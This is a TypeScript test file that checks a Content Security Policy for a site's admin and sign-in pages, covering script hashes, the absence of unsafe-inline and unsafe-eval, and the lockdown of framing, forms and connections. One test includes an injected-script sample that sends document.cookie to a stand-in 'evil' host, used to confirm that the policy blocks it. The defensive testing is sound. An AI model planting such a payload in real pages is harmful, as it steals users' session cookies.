import { createHash } from "node:crypto";
import { describe, expect, test } from "bun:test";
import { adminCsp, isAdminPath, isStrictCspPath } from "./admin-csp";

const sha = (s: string) => `'sha256-${createHash("sha256").update(s).digest("base64")}'`;
const THEME = `try{var t=localStorage.getItem("rfy_theme");document.documentElement.dataset.theme=t==="light"?"light":"dark"}catch(e){}`;
const KIT = `{ __sveltekit_abc = { base: "" }; const element = document.currentScript.parentElement; }`;
const page = (extra = "") => `<html><head><script>${THEME}</script><script type="module" src="/_app/x.js"></script></head><body><script>${KIT}</script>${extra}</body></html>`;
const directive = (csp: string, name: string) => csp.split(";").map((s) => s.trim()).find((s) => s.startsWith(name + " ")) ?? "";

describe("admin page CSP", () => {
  test("applies to /admin and below, not to other pages", () => {
    expect(isAdminPath("/admin")).toBe(true);
    expect(isAdminPath("/admin/x")).toBe(true);
    expect(isAdminPath("/administrator")).toBe(false);
    expect(isAdminPath("/lab/1")).toBe(false);
  });
  test("scripts: same-origin files plus exactly the page's own two inline scripts, by hash; no unsafe-inline, no eval", () => {
    const csp = adminCsp(page(), false);
    const s = directive(csp, "script-src");
    expect(s).toContain("'self'");
    expect(s).toContain(sha(THEME));
    expect(s).toContain(sha(KIT));
    expect(s).not.toContain("unsafe-inline");
    expect(s).not.toContain("unsafe-eval");
  });
  test("an inline script that is neither the theme bootstrap nor SvelteKit's is not allowed", () => {
    const evil = `fetch("//evil/"+document.cookie)`;
    const csp = adminCsp(page(`<script>${evil}</script>`), false);
    expect(directive(csp, "script-src")).not.toContain(sha(evil));
  });
  test("locks down plugins, base, framing, forms and connections", () => {
    const csp = adminCsp(page(), false);
    expect(directive(csp, "default-src")).toBe("default-src 'self'");
    expect(csp).toContain("object-src 'none'");
    expect(csp).toContain("base-uri 'none'");
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("form-action 'self'");
    expect(directive(csp, "connect-src")).toBe("connect-src 'self'");
    expect(directive(csp, "img-src")).not.toContain("http");
  });
  test("dev adds the HMR websocket and nothing else changes", () => {
    expect(directive(adminCsp(page(), true), "connect-src")).toContain("ws:");
    expect(directive(adminCsp(page(), false), "connect-src")).not.toContain("ws:");
  });
});

describe("isStrictCspPath", () => {
  test("admin and the sign-in form (it takes a password), nothing else", () => {
    for (const p of ["/admin", "/admin/x", "/sign-in", "/sign-in/"]) expect(isStrictCspPath(p)).toBe(true);
    for (const p of ["/", "/lab/1", "/sign-inx", "/administrator"]) expect(isStrictCspPath(p)).toBe(false);
  });
});
